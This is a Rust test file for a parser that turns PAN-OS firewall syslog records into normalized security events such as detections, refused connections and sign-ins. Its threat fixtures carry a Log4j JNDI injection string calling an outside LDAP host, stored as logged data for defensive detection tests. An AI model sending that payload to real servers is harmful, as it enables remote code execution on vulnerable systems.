//! `PaloAltoLogParser.test.ts`: Palo Alto Networks' own syslog - a record of each log type
//! PAN-OS writes, built from the documented Format lines, becomes the security event its kind
//! is, or stays a log, with its fields under PAN-OS's own names, and every line kept passes
//! the database's prefilter.

use std::time::Instant;

use ou_security::log_parsers::palo_alto::{
    palo_alto_fields, palo_alto_prefilter_groups, parse, read_palo_alto_record, read_pan_os_threat,
    split_pan_os_fields, PALO_ALTO_BLOCK_ACTIONS, PALO_ALTO_THREAT_SUBTYPES,
};
use ou_security::log_parsers::{
    matches_security_log_prefilter, parse_security_log_line, SECURITY_LOG_FORMAT_ATTRIBUTE,
};
use ou_security::normalized_event::NormalizedEvent;
use serde_json::Value;

use super::common::{log_line, SeededRandom};
use super::firewall_fixtures::{lines, pan_format, pan_line, pan_record, PAN_SERIAL};

fn parse_line(body: &str) -> Vec<NormalizedEvent> {
    parse(&log_line(body))
}

fn only(name: &str) -> NormalizedEvent {
    let mut events = parse_line(&pan_line(name));

    assert_eq!(events.len(), 1, "{name}");

    events.remove(0)
}

fn attribute<'a>(event: &'a NormalizedEvent, key: &str) -> Option<&'a str> {
    event.attributes.get(key).and_then(Value::as_str)
}

/// `VARIABLE_NAMES`: a documented name as PAN-OS's variable name for it.
fn variable_name(documented: &str) -> Option<&'static str> {
    Some(match documented {
        "Receive Time" => "receive_time",
        "Serial Number" => "serial",
        "Type" => "type",
        "Threat/Content Type" => "subtype",
        "Generated Time" => "time_generated",
        "Source Address" => "src",
        "Destination Address" => "dst",
        "NAT Source IP" => "natsrc",
        "NAT Destination IP" => "natdst",
        "Rule Name" => "rule",
        "Source User" => "srcuser",
        "Destination User" => "dstuser",
        "Application" => "app",
        "Virtual System" => "vsys",
        "Source Zone" => "from",
        "Destination Zone" => "to",
        "Inbound Interface" => "inbound_if",
        "Outbound Interface" => "outbound_if",
        "Log Action" => "logset",
        "Session ID" => "sessionid",
        "Repeat Count" => "repeatcnt",
        "Source Port" => "sport",
        "Destination Port" => "dport",
        "NAT Source Port" => "natsport",
        "NAT Destination Port" => "natdport",
        "Flags" => "flags",
        "Protocol" => "proto",
        "Action" => "action",
        "Bytes" => "bytes",
        "Bytes Sent" => "bytes_sent",
        "Bytes Received" => "bytes_received",
        "Packets" => "packets",
        "Start Time" => "start",
        "Elapsed Time" => "elapsed",
        "Category" => "category",
        "Sequence Number" => "seqno",
        "Action Flags" => "actionflags",
        "Source Country" | "Source Location" => "srcloc",
        "Destination Country" | "Destination Location" => "dstloc",
        "Packets Sent" => "pkts_sent",
        "Packets Received" => "pkts_received",
        "Session End Reason" => "session_end_reason",
        "URL/Filename" => "misc",
        "Threat ID" => "threatid",
        "Severity" => "severity",
        "Direction" => "direction",
        "Content Type" => "contenttype",
        "PCAP_ID" => "pcap_id",
        "File Digest" => "filedigest",
        "Cloud" => "cloud",
        "URL Index" => "url_idx",
        "User Agent" => "user_agent",
        "File Type" => "filetype",
        "X-Forwarded-For" => "xff",
        "Referer" => "referer",
        "Sender" => "sender",
        "Subject" => "subject",
        "Recipient" => "recipient",
        "Report ID" => "reportid",
        "Event ID" => "eventid",
        "Stage" => "stage",
        "Authentication Method" => "auth_method",
        "Tunnel Type" => "tunnel_type",
        "Source Region" => "srcregion",
        "Machine Name" => "machinename",
        "Public IP" => "public_ip",
        "Public IPv6" => "public_ipv6",
        "Private IP" => "private_ip",
        "Private IPv6" => "private_ipv6",
        "Host ID" => "hostid",
        "Client Version" => "client_ver",
        "Client OS" => "client_os",
        "Client OS Version" => "client_os_ver",
        "Reason" => "reason",
        "Error" => "error",
        "Description" => "opaque",
        "Status" => "status",
        "Location" => "location",
        "Login Duration" => "login_duration",
        "Connect Method" => "connect_method",
        "Error Code" => "error_code",
        "Portal" => "portal",
        "Object" => "object",
        "Module" => "module",
        "Host" => "host",
        "Command" => "cmd",
        "Admin" => "admin",
        "Client" => "client",
        "Result" => "result",
        "Configuration Path" => "path",
        "Before Change Detail" => "before_change_detail",
        "After Change Detail" => "after_change_detail",
        _ => return None,
    })
}

#[test]
fn each_log_types_layout_names_each_documented_field_where_pan_os_writes_it() {
    for log_type in ["TRAFFIC", "THREAT", "GLOBALPROTECT", "SYSTEM", "CONFIG"] {
        let documented = pan_format(log_type);

        for (index, name) in palo_alto_fields(log_type).into_iter().enumerate() {
            let documented_name = documented.get(index).map(String::as_str).unwrap_or("");

            if documented_name == "FUTURE_USE" {
                assert_eq!((index, name), (index, ""), "{log_type}");
                continue;
            }

            // The second Serial Number of a GlobalProtect record is the client's.
            if log_type == "GLOBALPROTECT" && index == 20 {
                assert_eq!(name, "serialnumber");
                continue;
            }

            assert_eq!(
                (index, documented_name, Some(name)),
                (index, documented_name, variable_name(documented_name)),
                "{log_type}"
            );
        }
    }
}

#[test]
fn a_record_reads_every_field_it_was_given_by_its_pan_os_name() {
    let record = read_palo_alto_record(&pan_line("threatVulnerability"));

    assert!(record.is_some());

    let Some(record) = record else {
        return;
    };

    assert_eq!(record.log_type, "THREAT");

    for (name, value) in [
        ("serial", PAN_SERIAL),
        ("type", "THREAT"),
        ("subtype", "vulnerability"),
        ("src", "203.0.113.7"),
        ("dst", "192.0.2.20"),
        ("rule", "allow-web"),
        ("app", "web-browsing"),
        ("sport", "52314"),
        ("dport", "80"),
        ("proto", "tcp"),
        ("action", "reset-both"),
        ("misc", "/index.php?x=${jndi:ldap://203.0.113.7/a}"),
        (
            "threatid",
            "Apache Log4j Remote Code Execution Vulnerability(91991)",
        ),
        ("severity", "critical"),
        ("seqno", "7000001234"),
    ] {
        assert_eq!((name, record.field(name)), (name, value));
    }
}

#[test]
fn a_quoted_field_keeps_its_commas_and_a_doubled_quote_is_one_quote() {
    assert_eq!(
        split_pan_os_fields("1,\"a, b\",c,\"say \"\"hi\"\"\","),
        ["1", "a, b", "c", "say \"hi\"", ""]
    );
}

#[test]
fn a_record_is_found_after_any_syslog_header_or_none() {
    for header in [
        "",
        "<14>Oct 30 10:00:00 PA-3220 ",
        "<14>1 2026-10-30T10:00:00Z PA-3220 - - - - ",
        "Oct 30 10:00:00 PA-3220:",
        "Oct 30 10:00:00 PA-3220: ",
    ] {
        let line = pan_record(
            "TRAFFIC",
            &[
                ("Threat/Content Type", "deny"),
                ("Source Address", "203.0.113.99"),
                ("Destination Address", "192.0.2.5"),
                ("Action", "deny"),
            ],
            Some(header),
        );
        let source = read_palo_alto_record(&line).map(|record| record.field("src").to_owned());

        assert_eq!((header, source.as_deref()), (header, Some("203.0.113.99")));
    }
}

#[test]
fn a_line_that_only_looks_like_one_is_not_a_record() {
    for line in [
        "THREAT detected on the firewall",
        "1,yesterday,012801000000,THREAT,virus,",
        "1,2026/10/30 10:00:00,serial with spaces,THREAT,virus,",
        "12345678901,2026/10/30 10:00:00,012801000000,THREAT,virus,",
        "1,2026/10/30 10:00:00,,THREAT,virus,",
        "",
    ] {
        assert_eq!((line, read_palo_alto_record(line)), (line, None));
    }
}

#[test]
fn a_threat_the_firewall_found_is_a_detection_finding_with_its_own_name_id_and_severity() {
    let event = only("threatVulnerability");

    assert_eq!(event.class_name, "Detection Finding");
    assert_eq!(event.activity_name, "Create");
    assert_eq!(event.status_name, "Blocked");
    assert_eq!(event.severity_name, "Critical");
    assert_eq!(
        event.rule_name,
        "Apache Log4j Remote Code Execution Vulnerability"
    );
    assert_eq!(event.rule_id, "91991");
    assert_eq!(event.vendor_name, "Palo Alto Networks");
    assert_eq!(event.product_name, "PAN-OS");
    assert_eq!(event.principal_ip, "203.0.113.7");
    assert_eq!(event.target_ip, "192.0.2.20");
    assert_eq!(event.target_port, 80);
    assert_eq!(
        event.target_resource,
        "/index.php?x=${jndi:ldap://203.0.113.7/a}"
    );
    assert_eq!(
        event.event_uid,
        format!("panos:{PAN_SERIAL}:THREAT:7000001234")
    );
    assert_eq!(
        event.message,
        "Apache Log4j Remote Code Execution Vulnerability from 203.0.113.7 to 192.0.2.20:80 (reset-both)"
    );
    assert_eq!(
        attribute(&event, SECURITY_LOG_FORMAT_ATTRIBUTE),
        Some("palo-alto")
    );
    assert_eq!(
        attribute(&event, "panos.threatid"),
        Some("Apache Log4j Remote Code Execution Vulnerability(91991)")
    );
}

#[test]
fn spyware_sinkholed_and_a_virus_only_alerted_on_are_findings_too_whatever_was_done() {
    let spyware = only("threatSpyware");
    let virus = only("threatVirus");

    assert_eq!(
        (
            spyware.rule_name.as_str(),
            spyware.status_name.as_str(),
            spyware.severity_name.as_str()
        ),
        ("Cobalt Strike Beacon C2", "Blocked", "High")
    );
    assert_eq!(spyware.principal_user, "corp\\alice");
    assert_eq!(
        (
            virus.rule_name.as_str(),
            virus.status_name.as_str(),
            virus.severity_name.as_str()
        ),
        ("Virus/Win32.WGeneric.abc", "Detected", "Medium")
    );
    assert_eq!(virus.target_user, "corp\\bob");
}

#[test]
fn a_wildfire_verdict_is_a_finding_unless_it_is_benign() {
    assert_eq!(only("threatWildfireMalicious").severity_name, "High");
    assert_eq!(parse_line(&pan_line("threatWildfireBenign")), []);
}

#[test]
fn a_url_blocked_is_a_refused_request_one_only_alerted_on_stays_a_log() {
    let blocked = only("threatUrlBlocked");

    assert_eq!(blocked.class_name, "HTTP Activity");
    assert_eq!(blocked.activity_name, "Request");
    assert_eq!(blocked.status_name, "Blocked");
    assert_eq!(blocked.target_resource, "malware.example/payload");
    assert_eq!(blocked.principal_user, "corp\\alice");
    assert_eq!(
        blocked.message,
        "Request to malware.example/payload blocked from 192.0.2.10 (malware)"
    );
    assert_eq!(parse_line(&pan_line("threatUrlAlert")), []);
}

#[test]
fn a_file_blocked_by_a_profile_is_a_finding_one_only_logged_stays_a_log() {
    let event = only("threatFileBlocked");

    assert_eq!(event.class_name, "Detection Finding");
    assert_eq!(event.status_name, "Blocked");
    assert_eq!(event.rule_name, "PowerShell Script 1");
    assert_eq!(event.target_resource, "tool.ps1");
    assert_eq!(parse_line(&pan_line("threatFileAlert")), []);
}

#[test]
fn a_connection_denied_or_reset_is_refused_network_activity_an_allowed_one_stays_a_log() {
    let event = only("trafficDeny");

    assert_eq!(event.class_name, "Network Activity");
    assert_eq!(event.activity_name, "Refuse");
    assert_eq!(event.status_name, "Blocked");
    assert_eq!(event.severity_name, "Low");
    assert_eq!(event.principal_ip, "203.0.113.99");
    assert_eq!(event.target_ip, "192.0.2.5");
    assert_eq!(event.target_port, 3389);
    assert_eq!(event.target_resource, "deny-rdp");
    assert_eq!(
        event.message,
        "ms-rdp from 203.0.113.99 to 192.0.2.5:3389 blocked (deny, rule deny-rdp)"
    );
    assert_eq!(only("trafficResetBoth").status_name, "Blocked");
    assert_eq!(parse_line(&pan_line("trafficAllow")), []);
}

#[test]
fn a_globalprotect_sign_in_failed_or_not_is_an_authentication_a_tunnel_coming_up_is_not() {
    let failed = only("globalProtectFailed");

    assert_eq!(failed.class_name, "Authentication");
    assert_eq!(failed.activity_name, "Logon");
    assert_eq!(failed.status_name, "Failure");
    assert_eq!(failed.severity_name, "Low");
    assert_eq!(failed.principal_user, "alice");
    assert_eq!(failed.principal_ip, "203.0.113.44");
    assert_eq!(failed.principal_host, "WKS-07");
    assert_eq!(failed.target_host, "GP-Portal");
    assert_eq!(
        failed.message,
        "Failed GlobalProtect sign-in for alice from 203.0.113.44 to GP-Portal: Authentication failed: Invalid username or password"
    );

    let signed_in = only("globalProtectSignedIn");

    assert_eq!(signed_in.status_name, "Success");
    assert_eq!(signed_in.severity_name, "Informational");
    assert_eq!(signed_in.principal_user, "bob");
    assert_eq!(parse_line(&pan_line("globalProtectConnected")), []);
}

#[test]
fn an_administrator_signing_in_failed_or_not_is_an_authentication_a_routing_message_is_not() {
    let failed = only("systemAuthFail");

    assert_eq!(failed.class_name, "Authentication");
    assert_eq!(failed.status_name, "Failure");
    assert_eq!(failed.principal_user, "admin");
    assert_eq!(failed.principal_ip, "203.0.113.7");
    assert_eq!(failed.target_host, PAN_SERIAL);
    assert_eq!(
        failed.message,
        format!(
            "Failed administrator sign-in for admin from 203.0.113.7 on the firewall {PAN_SERIAL}"
        )
    );

    let signed_in = only("systemLoggedIn");

    assert_eq!(signed_in.status_name, "Success");
    assert_eq!(signed_in.principal_user, "admin");
    assert_eq!(signed_in.principal_ip, "198.51.100.23");
    assert_eq!(parse_line(&pan_line("systemRouting")), []);
}

#[test]
fn an_administrators_configuration_change_is_api_activity_failed_ones_low() {
    let set = only("configSet");

    assert_eq!(set.class_name, "API Activity");
    assert_eq!(set.activity_name, "set");
    assert_eq!(set.status_name, "Success");
    assert_eq!(set.severity_name, "Informational");
    assert_eq!(set.principal_user, "admin");
    assert_eq!(set.principal_ip, "198.51.100.23");
    assert_eq!(
        set.target_resource,
        "vsys vsys1 rulebase security rules allow-any-any"
    );

    let failed = only("configCommitFailed");

    assert_eq!(failed.activity_name, "commit");
    assert_eq!(failed.status_name, "Failure");
    assert_eq!(failed.severity_name, "Low");
    assert_eq!(failed.principal_user, "carol");
}

#[test]
fn a_threats_name_and_id_are_read_as_pan_os_writes_them() {
    let read = |text: &str| read_pan_os_threat(text);

    assert_eq!(
        read("Eicar Test File(39040)"),
        ("Eicar Test File".to_owned(), "39040".to_owned())
    );
    assert_eq!(
        read("Windows Executable (EXE)(52020)"),
        ("Windows Executable (EXE)".to_owned(), "52020".to_owned())
    );
    assert_eq!(read("No id here"), ("No id here".to_owned(), String::new()));
    assert_eq!(read("Bad(id)"), ("Bad(id)".to_owned(), String::new()));
}

#[test]
fn the_whole_parser_chain_reads_a_pan_os_record_as_pan_os_not_as_the_web_attack_inside_it() {
    let events = parse_security_log_line(&log_line(&pan_line("threatVulnerability")));

    assert_eq!(events.len(), 1);
    assert_eq!(
        events
            .first()
            .and_then(|event| attribute(event, SECURITY_LOG_FORMAT_ATTRIBUTE)),
        Some("palo-alto")
    );
}

#[test]
fn the_prefilter_holds_every_record_kept() {
    for (name, line) in lines("panLines") {
        if !parse_line(&line).is_empty() {
            assert!(matches_security_log_prefilter(&line), "{name}");
        }
    }
}

#[test]
fn its_prefilter_words_are_lowercase_each_group_within_what_one_query_takes() {
    for (requires, any_of) in palo_alto_prefilter_groups() {
        for word in std::iter::once(&requires).chain(any_of.iter()) {
            assert_eq!(*word, word.to_lowercase());
        }

        assert!(any_of.len() < 255);
    }
}

#[test]
fn across_thousands_of_generated_records_of_every_type_subtype_action_and_quoting() {
    let mut random = SeededRandom::new(9101);
    let mut pick = |items: &[&'static str]| items[random.below(items.len())];
    let types = ["TRAFFIC", "THREAT", "GLOBALPROTECT", "SYSTEM", "CONFIG"];
    let subtypes: Vec<&str> = PALO_ALTO_THREAT_SUBTYPES
        .iter()
        .copied()
        .chain([
            "wildfire", "url", "file", "data", "start", "end", "deny", "drop", "auth", "general",
            "0",
        ])
        .collect();
    let actions: Vec<&str> = PALO_ALTO_BLOCK_ACTIONS
        .iter()
        .copied()
        .chain(["allow", "alert", "Allow", " deny", "deny ", ""])
        .collect();
    let words = [
        "gateway-auth",
        "portal-auth",
        "gateway-connected",
        "auth-fail",
        "auth-success",
        "general",
        "failed authentication for user 'admin'. From: 203.0.113.7.",
        "User admin logged in via Web from 198.51.100.23 using https",
        "Submitted",
        "Failed",
        "Succeeded",
        "Unauthorized",
        "failure",
        "success",
        "benign",
        "malicious",
        "a, b",
        "quoted \"word\"",
        "",
    ];
    let mut kept = 0;

    for _ in 0..20000 {
        let log_type = pick(&types);
        // Node builds the values object in this order, one pick at a time.
        let subtype = pick(&subtypes);
        let action = pick(&actions);
        let event_id = pick(&words);
        let description = pick(&words);
        let status = pick(&words);
        let result = pick(&words);
        let category = pick(&words);
        let values = [
            ("Threat/Content Type", subtype),
            ("Action", action),
            ("Source Address", "203.0.113.7"),
            ("Destination Address", "192.0.2.5"),
            ("Event ID", event_id),
            ("Description", description),
            ("Status", status),
            ("Result", result),
            ("Category", category),
            ("Threat ID", "Something(1234)"),
        ];
        let header = pick(&["", "<14>Oct 30 10:00:00 PA-3220 "]);
        let line = pan_record(log_type, &values, Some(header));

        if !parse_line(&line).is_empty() {
            kept += 1;
            assert!(matches_security_log_prefilter(&line), "{line}");
        }
    }

    // As many as Node keeps of the same records.
    assert!(kept > 3000);
    assert_eq!(kept, 8222);
}

#[test]
fn a_long_line_is_read_in_time_in_line_with_it() {
    let long_field = pan_record(
        "THREAT",
        &[
            ("Threat/Content Type", "virus"),
            ("URL/Filename", &format!("\"{}\"", "a,".repeat(200_000))),
            ("Action", "alert"),
        ],
        None,
    );
    let commas = format!(
        "1,2026/10/30 10:00:00,{PAN_SERIAL},THREAT,virus,{}",
        ",".repeat(400_000)
    );
    let markers = ",THREAT,".repeat(50_000);
    let started = Instant::now();

    parse_line(&long_field);
    parse_line(&commas);
    parse_line(&markers);

    assert!(started.elapsed().as_millis() < 2000);
}
